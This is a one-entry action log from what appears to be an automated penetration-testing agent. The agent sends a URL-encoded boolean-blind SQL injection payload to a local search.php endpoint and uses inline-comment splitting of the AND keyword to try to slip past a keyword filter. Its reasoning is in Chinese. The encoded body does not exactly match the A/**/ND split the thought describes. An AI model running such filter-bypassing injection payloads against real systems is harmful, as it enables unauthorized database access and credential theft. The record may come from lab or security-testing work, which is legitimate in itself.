# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试内联注释分割A/**/ND是否绕过过滤器

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect filtered(77B) or normal(372B) to determine if A/**/ND bypasses keyword filter","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"username=admin%27%20A%2F%2A%2F%2AND%2F%2A%2F%201%3D1--%20","content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"human_readable_thought":"测试内联注释分割A/**/ND是否绕过过滤器","identifier":"bool_blind_inline_comment_test","next_movements":[{"id":"bool_blind_test","op":"doing"}]}
```

